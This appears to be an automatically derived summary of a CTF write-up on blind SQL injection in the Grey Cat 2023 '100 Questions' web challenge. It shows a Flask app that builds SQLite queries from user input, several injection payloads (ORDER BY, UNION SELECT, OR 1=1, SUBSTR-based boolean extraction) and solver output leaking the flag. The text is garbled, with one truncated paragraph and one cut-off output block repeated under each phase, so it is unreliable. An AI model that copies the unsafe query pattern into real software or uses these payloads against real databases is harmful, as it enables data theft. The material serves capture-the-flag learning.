# 100 Questions

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0F021CC6105CBB85`
> Repository: siunam321/CTF-Writeups
> Original path: Grey-Cat-The-Flag-2023-Qualifiers/Web/100-Questions/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Grey-Cat-The-Flag-2023-Qualifiers/Web/100-Questions/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Grey Cat The Flag 2023 Qualifiers
**Difficulty:** 

## Description

137 solves / 50 points Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Concept

137 solves / 50 points Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for 100 Questions and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

python, file

## Phases

### enumeration: Enumeration

Home page: In here, we can type an answer based on the question's equation. In this challenge, we can download a file: In app.py, we can see the web application's main logic: In route /, it'll check the qn_id GET parameter's value is digit or not, and is between 1 to 100. So... No Server-Side Template Injection (SSTI) :( Next, it'll fetch the question based on the qn_id GET parameter's value: As you can see, it doesn't have any prepared statement. But, since qn_id is validated, we can't do SQL i

```bash
┌[siunam♥earth]-(~/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/100-Questions)-[2023.05.20|11:58:13(HKT)]
└> file dist.zip
dist.zip: Zip archive data, at least v2.0 to extract, compression method=deflate
┌[siunam♥earth]-(~/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/100-Questions)-[2023.05.20|11:58:15(HKT)]
└> unzip dist.zip
Archive:  dist.zip
  inflating: app.py
  inflating: database.db
 extracting: requirements.txt
  inflating: templates/index.html
```

### enumeration: Enumeration (command 2)

Home page: In here, we can type an answer based on the question's equation. In this challenge, we can download a file: In app.py, we can see the web application's main logic: In route /, it'll check the qn_id GET parameter's value is digit or not, and is between 1 to 100. So... No Server-Side Template Injection (SSTI) :( Next, it'll fetch the question based on the qn_id GET parameter's value: As you can see, it doesn't have any prepared statement. But, since qn_id is validated, we can't do SQL i

```python
from flask import Flask, render_template, request
import sqlite3

app = Flask(__name__)

@app.route("/", methods=["GET"])
def index():
    qn_id, ans= request.args.get("qn_id", default="1"), request.args.get("ans", default="")

    # id check, i don't want anyone to pollute the inputs >:(
    if not (qn_id and qn_id.isdigit() and int(qn_id) >= 1 and int(qn_id) <= 100):
        # invalid!!!!!
        qn_id = 1
    
    # get question
    db = sqlite3.connect("database.db")
    cursor = db.execute(f"SELECT Question FROM QNA WHERE ID = {qn_id}")
    qn = cursor.fetchone()[0]

    # check answer
    cursor = db.execute(f"SELECT * FROM QNA WHERE ID = {qn_id} AND Answer = '{ans}'")
    result = cursor.fetchall()
    correct = True if result != [] else False

    return render_template("index.html", qn_id=qn_id, qn=qn, ans=ans, correct=correct)

if __name__ == "__main__":
    app.run()
```

### enumeration: Enumeration (command 3)

Home page: In here, we can type an answer based on the question's equation. In this challenge, we can download a file: In app.py, we can see the web application's main logic: In route /, it'll check the qn_id GET parameter's value is digit or not, and is between 1 to 100. So... No Server-Side Template Injection (SSTI) :( Next, it'll fetch the question based on the qn_id GET parameter's value: As you can see, it doesn't have any prepared statement. But, since qn_id is validated, we can't do SQL i

```python
# get question
    db = sqlite3.connect("database.db")
    cursor = db.execute(f"SELECT Question FROM QNA WHERE ID = {qn_id}")
    qn = cursor.fetchone()[0]
```

### exploitation: Exploitation

That being said, we need to exfiltrate data from the database via SQL injection. Since there's no data is returned after the SQL query, Union-based SQL injection doesn't work in here. We try that: Found 3 columns in table QNA: Note: ORDER BY 4 will trigger "500 INTERNAL SERVER ERROR", which means there are 3 columns. No data is returned: Hence, this is a Blind-based SQL injection. More specifically, it's blind SQL injection with conditional responses: That being said, we should be able to exfilt

Documented artifact:
' ORDER BY 3-- -

**Expected:** ┌[siunam♥earth]-(~/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/100-Questions)-[2023.05.20|13:32:57(HKT)]
└> python3 solve.py
[...]
[+] Found answer: g in question ID 42, payload: 2' AND (SELECT SUBSTR(Answer, 1, 1) FROM QNA WHERE ID=42 LIMIT 1 OFFSET 0) = 'g'-- -
[+] Found answer: gr in question ID 42, payload: 2' AND (SELECT SUBSTR(Answer, 2, 1) FROM QNA WHERE ID=42 LIMIT 1 OFFSET 0) = 'r'-- -
[+] Found answer: gre in question ID 42, payload: 2' AND (SELECT SUBSTR(Answer, 3, 1) FROM QNA WHERE ID=42 LIMIT 1 OFFSET 0) = 'e'-- -
[+] Found answer: grey in question ID 42, payload: 2' AND (SELECT SUBSTR(Answer, 4, 1) FROM QNA WHERE ID=42 LIMIT 1 OFFSET 0) = 'y'-- -
[+] Found answer: grey{ in question ID 42, payload: 2' AND (SELECT SUBSTR(Answer, 5, 1) FROM QNA WHERE ID=42 LIMIT 1 OFFSET 0) = '{'-- -
[+] Found answer: grey{1 in question ID 42, payload: 2' AND (SELECT SUBSTR(Answer, 6, 1) FROM QNA WHERE ID=42 LIMIT 1 OFFSET 0) = '1'-- -
[+] Found answer: grey{1_ in question ID 42, payload: 2' A

### exploitation: Exploitation (command 2)

That being said, we need to exfiltrate data from the database via SQL injection. Since there's no data is returned after the SQL query, Union-based SQL injection doesn't work in here. We try that: Found 3 columns in table QNA: Note: ORDER BY 4 will trigger "500 INTERNAL SERVER ERROR", which means there are 3 columns. No data is returned: Hence, this is a Blind-based SQL injection. More specifically, it's blind SQL injection with conditional responses: That being said, we should be able to exfilt

Documented artifact:
' UNION SELECT 'string1','string2','string3'-- -

**Expected:** ┌[siunam♥earth]-(~/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/100-Questions)-[2023.05.20|13:32:57(HKT)]
└> python3 solve.py
[...]
[+] Found answer: g in question ID 42, payload: 2' AND (SELECT SUBSTR(Answer, 1, 1) FROM QNA WHERE ID=42 LIMIT 1 OFFSET 0) = 'g'-- -
[+] Found answer: gr in question ID 42, payload: 2' AND (SELECT SUBSTR(Answer, 2, 1) FROM QNA WHERE ID=42 LIMIT 1 OFFSET 0) = 'r'-- -
[+] Found answer: gre in question ID 42, payload: 2' AND (SELECT SUBSTR(Answer, 3, 1) FROM QNA WHERE ID=42 LIMIT 1 OFFSET 0) = 'e'-- -
[+] Found answer: grey in question ID 42, payload: 2' AND (SELECT SUBSTR(Answer, 4, 1) FROM QNA WHERE ID=42 LIMIT 1 OFFSET 0) = 'y'-- -
[+] Found answer: grey{ in question ID 42, payload: 2' AND (SELECT SUBSTR(Answer, 5, 1) FROM QNA WHERE ID=42 LIMIT 1 OFFSET 0) = '{'-- -
[+] Found answer: grey{1 in question ID 42, payload: 2' AND (SELECT SUBSTR(Answer, 6, 1) FROM QNA WHERE ID=42 LIMIT 1 OFFSET 0) = '1'-- -
[+] Found answer: grey{1_ in question ID 42, payload: 2' A

### exploitation: Exploitation (command 3)

That being said, we need to exfiltrate data from the database via SQL injection. Since there's no data is returned after the SQL query, Union-based SQL injection doesn't work in here. We try that: Found 3 columns in table QNA: Note: ORDER BY 4 will trigger "500 INTERNAL SERVER ERROR", which means there are 3 columns. No data is returned: Hence, this is a Blind-based SQL injection. More specifically, it's blind SQL injection with conditional responses: That being said, we should be able to exfilt

Documented artifact:
' OR 1=1-- -
' OR 1=2-- -

**Expected:** ┌[siunam♥earth]-(~/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/100-Questions)-[2023.05.20|13:32:57(HKT)]
└> python3 solve.py
[...]
[+] Found answer: g in question ID 42, payload: 2' AND (SELECT SUBSTR(Answer, 1, 1) FROM QNA WHERE ID=42 LIMIT 1 OFFSET 0) = 'g'-- -
[+] Found answer: gr in question ID 42, payload: 2' AND (SELECT SUBSTR(Answer, 2, 1) FROM QNA WHERE ID=42 LIMIT 1 OFFSET 0) = 'r'-- -
[+] Found answer: gre in question ID 42, payload: 2' AND (SELECT SUBSTR(Answer, 3, 1) FROM QNA WHERE ID=42 LIMIT 1 OFFSET 0) = 'e'-- -
[+] Found answer: grey in question ID 42, payload: 2' AND (SELECT SUBSTR(Answer, 4, 1) FROM QNA WHERE ID=42 LIMIT 1 OFFSET 0) = 'y'-- -
[+] Found answer: grey{ in question ID 42, payload: 2' AND (SELECT SUBSTR(Answer, 5, 1) FROM QNA WHERE ID=42 LIMIT 1 OFFSET 0) = '{'-- -
[+] Found answer: grey{1 in question ID 42, payload: 2' AND (SELECT SUBSTR(Answer, 6, 1) FROM QNA WHERE ID=42 LIMIT 1 OFFSET 0) = '1'-- -
[+] Found answer: grey{1_ in question ID 42, payload: 2' A

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Grey-Cat-The-Flag-2023-Qualifiers/Web/100-Questions/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Grey-Cat-The-Flag-2023-Qualifiers/Web/100-Questions/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
